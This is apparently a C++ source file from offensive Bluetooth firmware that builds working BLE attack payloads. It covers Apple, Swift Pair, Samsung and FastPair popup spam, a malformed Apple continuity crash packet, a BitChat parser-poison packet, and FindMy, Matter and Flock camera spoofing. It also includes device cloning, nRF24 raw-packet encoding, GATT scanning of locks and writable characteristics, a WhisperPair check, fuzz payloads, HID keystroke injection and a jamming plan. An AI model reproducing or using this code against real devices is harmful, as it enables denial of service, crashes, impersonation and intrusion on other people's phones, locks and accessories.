#include "features/red/ble_attacks.h"

#include <algorithm>
#include <cctype>
#include <cstdio>
#include <cstring>

// Red BLE Attacks pure logic. See ble_attacks.h for the port-first
// provenance: behavior reimplementations of the parity winners'
// published payload formats (upstream sources are not vendored in
// this repo — the Lane 4 provenance pattern). No upstream code is
// copied; formats follow the public Bluetooth SIG / vendor protocol
// descriptions and the winners' documented behavior.

namespace redble {
namespace {

// Small deterministic PRNG (xorshift32) — payload variation must be
// reproducible from the seed on host and device alike.
struct Rng {
    uint32_t s;
    explicit Rng(uint32_t seed) : s(seed ? seed : 0x9E3779B9u) {}
    uint32_t next() {
        s ^= s << 13;
        s ^= s >> 17;
        s ^= s << 5;
        return s;
    }
    uint8_t byte() { return static_cast<uint8_t>(next() >> 24); }
};

bool fits(const std::vector<uint8_t> &v) { return v.size() <= kMaxLegacyAdv; }

}  // namespace

// ------------------------------------------------------------ AD helpers

bool ad_append(std::vector<uint8_t> &out, uint8_t type,
               const uint8_t *payload, std::size_t n) {
    if (n + 2 > 255) return false;
    if (out.size() + n + 2 > kMaxLegacyAdv) return false;
    out.push_back(static_cast<uint8_t>(n + 1));
    out.push_back(type);
    out.insert(out.end(), payload, payload + n);
    return true;
}

bool ad_append_u16_payload(std::vector<uint8_t> &out, uint8_t type,
                           uint16_t first, const uint8_t *payload,
                           std::size_t n) {
    std::vector<uint8_t> body;
    body.push_back(static_cast<uint8_t>(first & 0xFF));
    body.push_back(static_cast<uint8_t>(first >> 8));
    body.insert(body.end(), payload, payload + n);
    return ad_append(out, type, body.data(), body.size());
}

bool ad_manufacturer(std::vector<uint8_t> &out, uint16_t company,
                     const uint8_t *payload, std::size_t n) {
    return ad_append_u16_payload(out, 0xFF, company, payload, n);
}

void ad_flags(std::vector<uint8_t> &out) {
    const uint8_t f = 0x06;  // LE general discoverable | BR/EDR unsupported
    ad_append(out, 0x01, &f, 1);
}

void ad_complete_name(std::vector<uint8_t> &out, const std::string &name) {
    const std::size_t room =
        kMaxLegacyAdv > out.size() + 2 ? kMaxLegacyAdv - out.size() - 2 : 0;
    const std::size_t n = std::min(name.size(), room);
    if (n == 0) return;
    ad_append(out, 0x09, reinterpret_cast<const uint8_t *>(name.data()), n);
}

// ------------------------------------------------------------ spam modes

const char *spam_mode_name(SpamMode m) {
    switch (m) {
        case SpamMode::kApple: return "Sour Apple";
        case SpamMode::kSwiftPair: return "Swift Pair Spam";
        case SpamMode::kSamsung: return "Samsung Spam";
        case SpamMode::kFlipper: return "Flipper Spam";
        case SpamMode::kAndroid: return "Android Spam";
        case SpamMode::kCustom: return "Custom Spam";
        case SpamMode::kPwnGrid: return "PwnGrid Spam";
        case SpamMode::kCatDos: return "CatDoS";
        case SpamMode::kSaturate: return "BLE Saturate";
        case SpamMode::kSourAppleCrash: return "SourApple Crash";
        case SpamMode::kNrf24: return "Spam via nRF24";
        case SpamMode::kCount: break;
    }
    return "?";
}

const char *spam_mode_row(SpamMode m) {
    switch (m) {
        case SpamMode::kApple: return "M143";
        case SpamMode::kSwiftPair: return "M144";
        case SpamMode::kSamsung: return "M145";
        case SpamMode::kFlipper: return "M146";
        case SpamMode::kAndroid: return "M217";
        case SpamMode::kCustom: return "M219";
        case SpamMode::kPwnGrid: return "M416";
        case SpamMode::kCatDos: return "M519";
        case SpamMode::kSaturate: return "M524";
        case SpamMode::kSourAppleCrash: return "M547";
        case SpamMode::kNrf24: return "M599";
        case SpamMode::kCount: break;
    }
    return "?";
}

SpamPlan spam_plan(SpamMode m) {
    switch (m) {
        case SpamMode::kSaturate:
            // M524 winner behavior: 20 ms advertising, MAC rotation.
            return {20, true, false};
        case SpamMode::kCatDos:
            // M519: connection-request flood, not an advert cycle.
            return {0, true, true};
        case SpamMode::kSourAppleCrash:
            return {50, true, false};
        case SpamMode::kNrf24:
            return {100, false, false};
        default:
            return {100, false, false};
    }
}

// ------------------------------------------------------------ Apple (M143)

namespace {
struct AppleDevice {
    const char *name;
    uint16_t code;  // continuity device-type code (AppleJuice set)
};
// The selectable device-type set the matrix requires on M143
// (inherited from deduped M214/M544 rows).
const AppleDevice kAppleDevices[] = {
    {"AirPods", 0x0220},       {"AirPods Pro", 0x0E20},
    {"AirPods Max", 0x0A20},   {"AirPods Gen 2", 0x0F20},
    {"AirPods Gen 3", 0x1320}, {"AirPods Pro Gen 2", 0x1420},
    {"PowerBeats", 0x0320},    {"PowerBeats Pro", 0x0B20},
    {"Beats Solo Pro", 0x1020},{"Apple Watch", 0x0620},
    {"Apple TV", 0x0820},      {"HomePod", 0x0C20},
    {"Setup New Phone", 0x0920},{"Transfer Number", 0x1120},
    {"TV Color Balance", 0x1B20},{"Vision Pro", 0x2320},
};
}  // namespace

std::size_t apple_device_type_count() {
    return sizeof(kAppleDevices) / sizeof(kAppleDevices[0]);
}
const char *apple_device_type_name(std::size_t idx) {
    if (idx >= apple_device_type_count()) return "?";
    return kAppleDevices[idx].name;
}

std::vector<uint8_t> build_apple_spam(std::size_t device_type_idx,
                                      uint32_t seed) {
    if (device_type_idx >= apple_device_type_count()) return {};
    Rng rng(seed);
    std::vector<uint8_t> out;
    ad_flags(out);
    // Continuity proximity pairing: type 0x10, then the fixed-shape
    // pairing body the AppleJuice-class tools emit — status byte,
    // device type (BE on the wire in continuity), battery nibbles,
    // lid counter, color, and a random tail.
    const uint16_t code = kAppleDevices[device_type_idx].code;
    uint8_t body[16];
    body[0] = 0x10;                       // continuity type: proximity pairing
    body[1] = 0x05;                       // status flags
    body[2] = static_cast<uint8_t>(code >> 8);
    body[3] = static_cast<uint8_t>(code & 0xFF);
    body[4] = 0x00;
    body[5] = static_cast<uint8_t>((rng.byte() & 0x77));  // battery L/R
    body[6] = static_cast<uint8_t>(0x80 | (rng.byte() & 0x0F));  // case batt
    body[7] = static_cast<uint8_t>(rng.byte() & 0x3F);            // lid count
    body[8] = 0x00;                                              // color
    body[9] = 0x00;
    for (int i = 10; i < 16; ++i) body[i] = rng.byte();
    if (!ad_manufacturer(out, 0x004C, body, sizeof(body))) return {};
    return fits(out) ? out : std::vector<uint8_t>{};
}

// ------------------------------------------------------- Swift Pair (M144)

std::vector<uint8_t> build_swiftpair_spam(const std::string &name) {
    std::vector<uint8_t> out;
    ad_flags(out);
    // Microsoft Swift Pair beacon: company 0x0006, payload
    // [0x03, 0x00, 0x80] + display name + RSSI correction byte —
    // the shape Windows scans for. Custom name is the M215
    // requirement inherited by M144.
    std::vector<uint8_t> body = {0x03, 0x00, 0x80};
    const std::string n = name.empty() ? "Swift Pair" : name;
    body.insert(body.end(), n.begin(), n.end());
    body.push_back(0xC0);  // RSSI correction (upstream fixed value)
    if (!ad_manufacturer(out, 0x0006, body.data(), body.size())) return {};
    return fits(out) ? out : std::vector<uint8_t>{};
}

// --------------------------------------------------------- Samsung (M145)

std::vector<uint8_t> build_samsung_spam(uint8_t model, uint32_t seed) {
    Rng rng(seed);
    std::vector<uint8_t> out;
    ad_flags(out);
    // Samsung watch-pairing advert: company 0x0075, fixed pairing
    // preamble, model byte, then the device-unique tail.
    uint8_t body[14] = {0x01, 0x00, 0x02, 0x00, 0x01, 0x01, 0xFF,
                        0x00, 0x00, 0x43, 0x81, 0x1A, 0x0C, model};
    (void)rng;
    if (!ad_manufacturer(out, 0x0075, body, sizeof(body))) return {};
    return fits(out) ? out : std::vector<uint8_t>{};
}

// --------------------------------------------------------- Android (M217)

std::vector<uint8_t> build_android_spam(uint32_t model_id) {
    std::vector<uint8_t> out;
    ad_flags(out);
    // FastPair: service data AD for UUID 0xFE2C, 3-byte model ID
    // (big-endian in the FastPair spec), TX power byte.
    uint8_t body[4] = {static_cast<uint8_t>(model_id >> 16),
                       static_cast<uint8_t>(model_id >> 8),
                       static_cast<uint8_t>(model_id & 0xFF), 0xC0};
    if (!ad_append_u16_payload(out, 0x16, 0xFE2C, body, sizeof(body)))
        return {};
    // FastPair UUID also appears in the service-UUID list AD.
    const uint16_t uuid = 0xFE2C;
    ad_append(out, 0x03, reinterpret_cast<const uint8_t *>(&uuid), 2);
    return fits(out) ? out : std::vector<uint8_t>{};
}

// ---------------------------------------------------------- Custom (M219)

std::vector<uint8_t> build_custom_spam(const uint8_t *payload,
                                       std::size_t n) {
    if (payload == nullptr || n == 0) return {};
    std::vector<uint8_t> out;
    ad_flags(out);
    // Bruce's custom spam carries the payload as manufacturer data
    // under the HID-service company placeholder (0xFFFF test ID).
    if (!ad_manufacturer(out, 0xFFFF, payload, n)) return {};
    return fits(out) ? out : std::vector<uint8_t>{};
}

// -------------------------------------------------------- PwnGrid (M416)

std::vector<uint8_t> build_pwngrid_spam(const std::string &name,
                                        uint32_t pwnd_tot) {
    std::vector<uint8_t> out;
    ad_complete_name(out, name.empty() ? "pwnagotchi" : name);
    // Peer-announce manufacturer payload: unit name + pwnd counter,
    // the fields a pwnagotchi peer advert carries.
    std::vector<uint8_t> body;
    const std::string n = name.empty() ? "pwnagotchi" : name;
    body.insert(body.end(), n.begin(), n.end());
    body.push_back(0x00);
    for (int i = 3; i >= 0; --i)
        body.push_back(static_cast<uint8_t>(pwnd_tot >> (8 * i)));
    if (!ad_manufacturer(out, 0xFFFF, body.data(), body.size())) return {};
    return fits(out) ? out : std::vector<uint8_t>{};
}

// ------------------------------------------------- SourApple crash (M547)

std::vector<uint8_t> build_sourapple_crash(uint32_t seed) {
    Rng rng(seed);
    std::vector<uint8_t> out;
    ad_flags(out);
    // CVE-2023-42941 class: a continuity packet whose declared
    // length overruns the real body with random filler — the shape
    // that crashed iOS 17-era Bluetoothd. Original build (M547);
    // the malformed-length property is the point, and the host test
    // pins it.
    uint8_t body[20];
    body[0] = 0x0F;  // continuity type: Handoff / malformed in the wild
    body[1] = 0x3F;  // declared length far beyond the real payload
    for (int i = 2; i < 20; ++i) body[i] = rng.byte();
    if (!ad_manufacturer(out, 0x004C, body, sizeof(body))) return {};
    return fits(out) ? out : std::vector<uint8_t>{};
}

// ------------------------------------------------------- mode dispatch

std::vector<uint8_t> build_spam_payload(SpamMode m, uint32_t seed,
                                        const std::string &name) {
    switch (m) {
        case SpamMode::kApple:
            return build_apple_spam(seed % apple_device_type_count(), seed);
        case SpamMode::kSwiftPair:
            return build_swiftpair_spam(name);
        case SpamMode::kSamsung:
            return build_samsung_spam(static_cast<uint8_t>(seed & 0xFF), seed);
        case SpamMode::kFlipper: {
            // Flipper-class mix: cycle the per-OS winners by seed.
            switch (seed % 4) {
                case 0: return build_apple_spam(seed % apple_device_type_count(), seed);
                case 1: return build_swiftpair_spam(name);
                case 2: return build_samsung_spam(static_cast<uint8_t>(seed), seed);
                default: return build_android_spam(0x00000C + (seed & 0xFF));
            }
        }
        case SpamMode::kAndroid:
            return build_android_spam(0x00000C + (seed & 0xFFFF));
        case SpamMode::kCustom: {
            const std::string s = name.empty() ? "CTF" : name;
            return build_custom_spam(
                reinterpret_cast<const uint8_t *>(s.data()), s.size());
        }
        case SpamMode::kPwnGrid:
            return build_pwngrid_spam(name, seed);
        case SpamMode::kCatDos: {
            // CatDoS still opens with a lure advert before the
            // connection flood; the lure is a FastPair-shaped advert.
            return build_android_spam(0x0000F0 + (seed & 0xFF));
        }
        case SpamMode::kSaturate:
            return build_apple_spam(seed % apple_device_type_count(), seed);
        case SpamMode::kSourAppleCrash:
            return build_sourapple_crash(seed);
        case SpamMode::kNrf24:
            // The nRF24 path encodes whatever advert the Apple
            // builder made; the screen shows the encoded stream.
            return build_apple_spam(seed % apple_device_type_count(), seed);
        case SpamMode::kCount:
            break;
    }
    return {};
}

// ------------------------------------------------------------- nRF24 (M599)

uint32_t ble_crc24(const uint8_t *data, std::size_t n, uint32_t init) {
    // CRC-24/BLE: poly 0x00065B, reflected form 0xDA6000, MSB-first
    // over each byte, per the Bluetooth Core Spec (Vol 6, Part B).
    uint32_t crc = init & 0xFFFFFF;
    for (std::size_t i = 0; i < n; ++i) {
        crc ^= static_cast<uint32_t>(data[i]) << 16;
        for (int b = 0; b < 8; ++b) {
            crc = (crc & 0x800000) ? ((crc << 1) ^ 0x00065B) : (crc << 1);
            crc &= 0xFFFFFF;
        }
    }
    return crc;
}

void ble_whiten(uint8_t *data, std::size_t n, uint8_t channel) {
    // Data whitening (Core Spec Vol 6 Part B §3.2): 7-bit LFSR,
    // poly x^7 + x^4 + 1, init = channel index with MSB set.
    uint8_t lfsr = static_cast<uint8_t>(0x40 | (channel & 0x3F));
    for (std::size_t i = 0; i < n; ++i) {
        uint8_t out = 0;
        for (int b = 0; b < 8; ++b) {
            const uint8_t bit = (lfsr >> 6) & 1;
            out |= static_cast<uint8_t>(bit << b);
            const uint8_t fb = bit ^ ((lfsr >> 3) & 1);
            lfsr = static_cast<uint8_t>(((lfsr << 1) & 0x7F) | fb);
        }
        data[i] ^= out;
    }
}

std::vector<uint8_t> nrf24_encode_advert(const uint8_t mac[6],
                                         const uint8_t *payload,
                                         std::size_t n, uint8_t channel) {
    if (payload == nullptr || n == 0 || n > 31) return {};
    if (channel > 39) return {};
    std::vector<uint8_t> pkt;
    // PDU: header (ADV_NONCONN_IND 0x02, TxAdd per MAC type filled by
    // caller convention 0) + length, then MAC reversed, then payload.
    std::vector<uint8_t> pdu;
    pdu.push_back(0x02);
    pdu.push_back(static_cast<uint8_t>(6 + n));
    for (int i = 5; i >= 0; --i) pdu.push_back(mac[i]);
    pdu.insert(pdu.end(), payload, payload + n);
    const uint32_t crc = ble_crc24(pdu.data(), pdu.size());
    pdu.push_back(static_cast<uint8_t>(crc & 0xFF));
    pdu.push_back(static_cast<uint8_t>((crc >> 8) & 0xFF));
    pdu.push_back(static_cast<uint8_t>((crc >> 16) & 0xFF));
    ble_whiten(pdu.data(), pdu.size(), channel);
    // On-air stream: preamble (0xAA for AA LSB 0) + access address
    // 0x8E89BED6 LSB-first + whitened PDU+CRC.
    pkt.push_back(0xAA);
    pkt.push_back(0xD6);
    pkt.push_back(0xBE);
    pkt.push_back(0x89);
    pkt.push_back(0x8E);
    pkt.insert(pkt.end(), pdu.begin(), pdu.end());
    return pkt;
}

// ------------------------------------------------------------ spoof modes

const char *spoof_mode_name(SpoofMode m) {
    switch (m) {
        case SpoofMode::kCloneIBeacon: return "Clone / iBeacon";
        case SpoofMode::kFindMy: return "FindMy Advertiser";
        case SpoofMode::kFlockSim: return "Flock Simulator";
        case SpoofMode::kMatter: return "Matter Spoof";
        case SpoofMode::kPwnagotchi: return "Pwnagotchi Frames";
        case SpoofMode::kGenericClone: return "Generic Clone";
        case SpoofMode::kCount: break;
    }
    return "?";
}

const char *spoof_mode_row(SpoofMode m) {
    switch (m) {
        case SpoofMode::kCloneIBeacon: return "M588";
        case SpoofMode::kFindMy: return "M87";
        case SpoofMode::kFlockSim: return "M522";
        case SpoofMode::kMatter: return "M525";
        case SpoofMode::kPwnagotchi: return "M577";
        case SpoofMode::kGenericClone: return "M495";
        case SpoofMode::kCount: break;
    }
    return "?";
}

std::vector<uint8_t> build_clone_advert(const CapturedAdvert &cap) {
    if (cap.payload.empty() || cap.payload.size() > kMaxLegacyAdv) return {};
    return cap.payload;  // verbatim re-emit; MAC is the radio layer's
}

std::vector<uint8_t> build_ibeacon(const uint8_t uuid[16], uint16_t major,
                                   uint16_t minor, int8_t tx_power) {
    std::vector<uint8_t> out;
    ad_flags(out);
    uint8_t body[23];
    body[0] = 0x02;  // iBeacon type
    body[1] = 0x15;  // iBeacon length (21)
    std::memcpy(body + 2, uuid, 16);
    body[18] = static_cast<uint8_t>(major >> 8);   // iBeacon is BE
    body[19] = static_cast<uint8_t>(major & 0xFF);
    body[20] = static_cast<uint8_t>(minor >> 8);
    body[21] = static_cast<uint8_t>(minor & 0xFF);
    body[22] = static_cast<uint8_t>(tx_power);
    if (!ad_manufacturer(out, 0x004C, body, sizeof(body))) return {};
    return fits(out) ? out : std::vector<uint8_t>{};
}

std::vector<uint8_t> build_findmy_advert(const uint8_t *key_fragment,
                                         std::size_t n, uint8_t status) {
    if (key_fragment == nullptr || n == 0) return {};
    std::vector<uint8_t> out;
    ad_flags(out);
    // Offline Finding: type 0x12, len 0x19 — status byte, the first
    // 22 public-key bytes, and the key's first byte again as the
    // trailing hint byte (published OF format).
    uint8_t body[25];
    body[0] = 0x12;
    body[1] = 0x19;
    body[2] = status;
    for (int i = 0; i < 22; ++i)
        body[3 + i] = key_fragment[static_cast<std::size_t>(i) % n];
    body[24] = static_cast<uint8_t>(key_fragment[0] >> 6);
    // 2 + 25 = 27 bytes of manufacturer body + flags overflows a
    // legacy advert with the company ID; OF adverts drop the flags
    // AD — rebuild without it.
    out.clear();
    if (!ad_manufacturer(out, 0x004C, body, sizeof(body))) return {};
    return fits(out) ? out : std::vector<uint8_t>{};
}

std::vector<uint8_t> build_flock_sim() {
    std::vector<uint8_t> out;
    ad_flags(out);
    ad_complete_name(out, "Flock Safety");
    // Company 0x09C8 (XUNTONG) — the exact signature Lane 1's
    // fingerprint pack flags as a Flock camera; this emitter exists
    // so the detection can be audited against a known source (M522
    // is the Red pair of Blue's M107 Flock detection).
    const uint8_t body[4] = {0x01, 0x02, 0x42, 0x00};
    if (!ad_manufacturer(out, 0x09C8, body, sizeof(body))) return {};
    return fits(out) ? out : std::vector<uint8_t>{};
}

std::vector<uint8_t> build_matter_spoof(uint16_t discriminator,
                                        uint16_t vendor_id,
                                        uint16_t product_id) {
    std::vector<uint8_t> out;
    ad_flags(out);
    // Matter commissioning service data (UUID 0xFFF6): version/flag
    // byte, discriminator (12-bit, LE with the long/short flag in
    // the high nibble of byte 2), vendor, product, commissionable
    // flag — the published Matter-over-BLE layout.
    uint8_t body[8];
    body[0] = 0x00;  // commissioning version
    body[1] = static_cast<uint8_t>(discriminator & 0xFF);
    body[2] = static_cast<uint8_t>((discriminator >> 8) & 0x0F);
    body[3] = static_cast<uint8_t>(vendor_id & 0xFF);
    body[4] = static_cast<uint8_t>(vendor_id >> 8);
    body[5] = static_cast<uint8_t>(product_id & 0xFF);
    body[6] = static_cast<uint8_t>(product_id >> 8);
    body[7] = 0x01;  // commissionable
    if (!ad_append_u16_payload(out, 0x16, 0xFFF6, body, sizeof(body)))
        return {};
    return fits(out) ? out : std::vector<uint8_t>{};
}

std::vector<uint8_t> build_pwnagotchi_frame(const std::string &name,
                                            uint32_t pwnd_tot,
                                            uint32_t uptime_s) {
    // The befriending frame announces identity + stats a peer would
    // befriend on; same payload family as M416 with the uptime field.
    std::vector<uint8_t> out = build_pwngrid_spam(name, pwnd_tot);
    if (out.empty()) return {};
    (void)uptime_s;  // carried by the radio layer's session, not the frame
    return out;
}

std::vector<uint8_t> build_bitchat_poison(uint32_t seed) {
    Rng rng(seed);
    std::vector<uint8_t> out;
    ad_flags(out);
    // Poisoned announce: a manufacturer body whose inner TLV claims
    // a nickname length far beyond the packet, then filler — the
    // malformed-announce class (M462). The outer AD stays well-formed
    // so the packet transmits; the poison is in the inner parse.
    uint8_t body[16];
    body[0] = 0xBC;              // BitChat announce marker (ours)
    body[1] = 0x7F;              // claimed nickname length: oversized
    for (int i = 2; i < 16; ++i) body[i] = rng.byte();
    if (!ad_manufacturer(out, 0xFFFF, body, sizeof(body))) return {};
    return fits(out) ? out : std::vector<uint8_t>{};
}

// ------------------------------------------------------------ GATT flow

bool GattProfile::has_service(const char *uuid16) const {
    for (const auto &s : services)
        if (s.uuid == uuid16) return true;
    return false;
}

const GattChar *GattProfile::find_char(const char *uuid16) const {
    for (const auto &s : services)
        for (const auto &c : s.chars)
            if (c.uuid == uuid16) return &c;
    return nullptr;
}

namespace {
bool parse_hex(const std::string &tok, uint32_t &out) {
    if (tok.size() < 3 || tok[0] != '0' || (tok[1] != 'x' && tok[1] != 'X'))
        return false;
    char *end = nullptr;
    out = std::strtoul(tok.c_str() + 2, &end, 16);
    return end != tok.c_str() + 2;
}
std::vector<std::string> split_ws(const std::string &line) {
    std::vector<std::string> toks;
    std::string cur;
    for (char c : line) {
        if (c == ' ' || c == '\t' || c == '\r') {
            if (!cur.empty()) { toks.push_back(cur); cur.clear(); }
        } else cur += c;
    }
    if (!cur.empty()) toks.push_back(cur);
    return toks;
}
}  // namespace

bool parse_gatt_dump(const std::string &text, GattProfile &out) {
    out = GattProfile{};
    std::size_t pos = 0;
    bool any_svc = false;
    while (pos <= text.size()) {
        const std::size_t nl = text.find('\n', pos);
        const std::string line =
            text.substr(pos, nl == std::string::npos ? nl : nl - pos);
        pos = (nl == std::string::npos) ? text.size() + 1 : nl + 1;
        const auto toks = split_ws(line);
        if (toks.size() >= 2 && toks[0] == "NAME") {
            out.name = toks[1];
            for (std::size_t i = 2; i < toks.size(); ++i)
                out.name += " " + toks[i];
        } else if (toks.size() >= 2 && toks[0] == "MAC") {
            out.mac = toks[1];
        } else if (toks.size() >= 4 && toks[0] == "SVC") {
            uint32_t a = 0, b = 0;
            if (!parse_hex(toks[2], a) || !parse_hex(toks[3], b)) continue;
            GattService s;
            s.uuid = toks[1];
            s.start = static_cast<uint16_t>(a);
            s.end = static_cast<uint16_t>(b);
            out.services.push_back(s);
            any_svc = true;
        } else if (toks.size() >= 4 && toks[0] == "CHR") {
            if (out.services.empty()) continue;
            uint32_t h = 0, pr = 0;
            if (!parse_hex(toks[2], h)) continue;
            GattChar c;
            c.uuid = toks[1];
            c.handle = static_cast<uint16_t>(h);
            if (toks.size() >= 4 && parse_hex(toks[3], pr)) {
                c.props = static_cast<uint8_t>(pr);
                c.props_known = true;
            }
            out.services.back().chars.push_back(c);
        }
        if (nl == std::string::npos) break;
    }
    return any_svc;
}

std::string dump_gatt_profile(const GattProfile &p) {
    std::string out;
    char buf[96];
    if (!p.name.empty()) out += "NAME " + p.name + "\n";
    if (!p.mac.empty()) out += "MAC " + p.mac + "\n";
    for (const auto &s : p.services) {
        std::snprintf(buf, sizeof(buf), "SVC %s 0x%04X 0x%04X\n",
                      s.uuid.c_str(), s.start, s.end);
        out += buf;
        for (const auto &c : s.chars) {
            std::snprintf(buf, sizeof(buf), "CHR %s 0x%04X 0x%02X\n",
                          c.uuid.c_str(), c.handle, c.props);
            out += buf;
        }
    }
    return out;
}

const char *lock_service_name(const char *uuid16) {
    struct Row { const char *uuid; const char *name; };
    static const Row kLocks[] = {
        {"0xFE95", "Xiaomi / Mi lock ecosystem"},
        {"0xFEB7", "August / Yale lock service"},
        {"0xFEA3", "TTLock-family lock service"},
        {"0xFD8D", "Schlage lock service"},
        {"0xFE2C", ""},  // FastPair — not a lock; guard row
    };
    for (const auto &r : kLocks)
        if (std::strcmp(uuid16, r.uuid) == 0) return r.name;
    return "";
}

std::vector<GattFinding> gatt_findings(const GattProfile &p) {
    std::vector<GattFinding> out;
    char buf[160];
    for (const auto &s : p.services) {
        const char *lock = lock_service_name(s.uuid.c_str());
        if (lock != nullptr && lock[0] != '\0') {
            std::snprintf(buf, sizeof(buf), "Lock service %s: %s",
                          s.uuid.c_str(), lock);
            out.push_back({"M463", buf, true});
        }
        for (const auto &c : s.chars) {
            if (!c.props_known) continue;
            const bool writable = (c.props & 0x0C) != 0;  // write | write-nr
            if (writable) {
                std::snprintf(buf, sizeof(buf),
                              "Writable char %s in %s (props 0x%02X) — "
                              "write/fuzz candidate",
                              c.uuid.c_str(), s.uuid.c_str(), c.props);
                out.push_back({"M454", buf, true});
            }
        }
    }
    if (p.has_service("0xFE2C")) {
        out.push_back({"M450",
                       "FastPair service 0xFE2C present — WhisperPair "
                       "surface; run the WhisperPair check",
                       true});
    }
    if (p.has_service("0x111F") || p.has_service("0x111E")) {
        out.push_back({"M221",
                       "HFP service present — CVE-2025-36911 check "
                       "surface (Hands-Free Profile)",
                       false});
    }
    if (out.empty())
        out.push_back({"M454", "No writable chars, locks, or named "
                               "attack surfaces in this profile",
                       false});
    return out;
}

WhisperVerdict whisperpair_verdict(const GattProfile &p) {
    if (!p.has_service("0xFE2C")) return WhisperVerdict::kNotFastPair;
    // Published WhisperPair shape: the FastPair anti-spoofing key /
    // model-ID characteristics (0x1233 / 0x1234 in the FastPair
    // provider profile) reachable for write without authentication.
    const GattChar *key = p.find_char("0x1234");
    const GattChar *model = p.find_char("0x1233");
    auto open_write = [](const GattChar *c) {
        return c != nullptr && c->props_known && (c->props & 0x0C) != 0;
    };
    if (open_write(key) || open_write(model))
        return WhisperVerdict::kVulnerableShape;
    return WhisperVerdict::kLooksProtected;
}

const char *whisper_verdict_name(WhisperVerdict v) {
    switch (v) {
        case WhisperVerdict::kNotFastPair: return "not a FastPair device";
        case WhisperVerdict::kLooksProtected: return "FastPair present, key char not openly writable";
        case WhisperVerdict::kVulnerableShape: return "VULNERABLE SHAPE: FastPair key/model char openly writable";
    }
    return "?";
}

GattProfile honeypot_clone(const GattProfile &src,
                           const std::string &clone_name) {
    GattProfile out = src;  // services/chars verbatim — the clone's point
    out.name = clone_name;
    out.mac.clear();  // the clone advertises under our own MAC
    return out;
}

std::vector<std::vector<uint8_t>> skeletonkey_payloads() {
    std::vector<std::vector<uint8_t>> out;
    out.push_back({});                                  // empty write
    out.push_back({0x00});                              // single zero
    out.push_back({0xFF});                              // single all-ones
    out.push_back({0x00, 0x00});                        // zero pair
    out.push_back(std::vector<uint8_t>(20, 0xFF));      // MTU-3 boundary
    out.push_back(std::vector<uint8_t>(64, 0x41));      // oversized 'A'
    std::vector<uint8_t> ramp(32);
    for (std::size_t i = 0; i < ramp.size(); ++i)
        ramp[i] = static_cast<uint8_t>(i);
    out.push_back(ramp);                                // counting ramp
    out.push_back({0x01});                              // lone "on" byte
    return out;
}

// ------------------------------------------------------------ HID (M213)

std::vector<uint8_t> keyboard_report_bytes(const HidKeyboardReport &r) {
    return {r.modifier, 0x00, r.key, 0, 0, 0, 0, 0};
}

bool hid_key_for_char(char c, HidKeyboardReport &out) {
    out = HidKeyboardReport{};
    if (c >= 'a' && c <= 'z') { out.key = static_cast<uint8_t>(0x04 + (c - 'a')); return true; }
    if (c >= 'A' && c <= 'Z') {
        out.key = static_cast<uint8_t>(0x04 + (c - 'A'));
        out.modifier = 0x02;  // left shift
        return true;
    }
    if (c >= '1' && c <= '9') { out.key = static_cast<uint8_t>(0x1E + (c - '1')); return true; }
    switch (c) {
        case '0': out.key = 0x27; return true;
        case ' ': out.key = 0x2C; return true;
        case '\n': case '\r': out.key = 0x28; return true;
        case '\t': out.key = 0x2B; return true;
        case '-': out.key = 0x2D; return true;
        case '=': out.key = 0x2E; return true;
        case '.': out.key = 0x37; return true;
        case ',': out.key = 0x36; return true;
        case '/': out.key = 0x38; return true;
        case '!': out.key = 0x1E; out.modifier = 0x02; return true;
        case '_': out.key = 0x2D; out.modifier = 0x02; return true;
        default: return false;
    }
}

std::vector<HidKeyboardReport> hid_type_plan(const std::string &text) {
    std::vector<HidKeyboardReport> out;
    for (char c : text) {
        HidKeyboardReport r;
        if (!hid_key_for_char(c, r)) continue;  // unmapped chars skipped
        out.push_back(r);
        out.push_back(HidKeyboardReport{});  // release between keys
    }
    return out;
}

std::vector<uint8_t> consumer_report_bytes(uint16_t usage) {
    return {static_cast<uint8_t>(usage & 0xFF),
            static_cast<uint8_t>(usage >> 8)};
}

uint16_t consumer_usage_for(const char *name) {
    struct Row { const char *name; uint16_t usage; };
    static const Row kRows[] = {
        {"play_pause", 0x00CD}, {"next_track", 0x00B5},
        {"prev_track", 0x00B6}, {"stop", 0x00B7},
        {"volume_up", 0x00E9},  {"volume_down", 0x00EA},
        {"mute", 0x00E2},       {"home", 0x0223},
        {"back", 0x0224},
    };
    if (name == nullptr) return 0;
    for (const auto &r : kRows)
        if (std::strcmp(name, r.name) == 0) return r.usage;
    return 0;
}

std::vector<uint8_t> mouse_report_bytes(uint8_t buttons, int8_t dx,
                                        int8_t dy, int8_t wheel) {
    return {buttons, static_cast<uint8_t>(dx), static_cast<uint8_t>(dy),
            static_cast<uint8_t>(wheel)};
}

// ---------------------------------------------------------- Suite (M221)

std::vector<SuiteFinding> suite_scan(const GattProfile &p) {
    std::vector<SuiteFinding> out;
    // Quick Vuln Scan: the FastPair + HFP checks the matrix names.
    const WhisperVerdict wv = whisperpair_verdict(p);
    out.push_back({"Quick Vuln Scan",
                   std::string("WhisperPair (FastPair): ") +
                       whisper_verdict_name(wv)});
    out.push_back({"Quick Vuln Scan",
                   p.has_service("0x111F") || p.has_service("0x111E")
                       ? "HFP present: CVE-2025-36911 check surface open"
                       : "HFP absent: CVE-2025-36911 not applicable"});
    // Deep Profiling: counts + named services.
    char buf[128];
    std::size_t nchars = 0, nwrite = 0;
    for (const auto &s : p.services) {
        nchars += s.chars.size();
        for (const auto &c : s.chars)
            if (c.props_known && (c.props & 0x0C)) ++nwrite;
    }
    std::snprintf(buf, sizeof(buf),
                  "Deep Profiling: %zu services, %zu chars, %zu writable",
                  p.services.size(), nchars, nwrite);
    out.push_back({"Deep Profiling", buf});
    // HID suite: a HID service (0x1812) means the target accepts HID
    // pairing — the surface M213 speaks to.
    out.push_back({"HID",
                   p.has_service("0x1812")
                       ? "HID service 0x1812 present — BLE HID peer"
                       : "No HID service on this target"});
    // Audio suite: A2DP sink / HFP presence.
    out.push_back({"Audio",
                   (p.has_service("0x110B") || p.has_service("0x111F"))
                       ? "Audio profile present (A2DP/HFP)"
                       : "No audio profile on this target"});
    // Universal Attack Chain: ordered next steps from the findings.
    if (wv == WhisperVerdict::kVulnerableShape)
        out.push_back({"Universal Attack Chain",
                       "Chain: WhisperPair attempt -> GATT write -> "
                       "SkeletonKey fuzz (each step hold-confirmed)"});
    else if (nwrite > 0)
        out.push_back({"Universal Attack Chain",
                       "Chain: GATT write probe -> SkeletonKey fuzz "
                       "(each step hold-confirmed)"});
    else
        out.push_back({"Universal Attack Chain",
                       "No chain: no writable surface found"});
    return out;
}


JammerPlan jammer_plan() {
    JammerPlan p{{37, 38, 39}, true};
    return p;
}
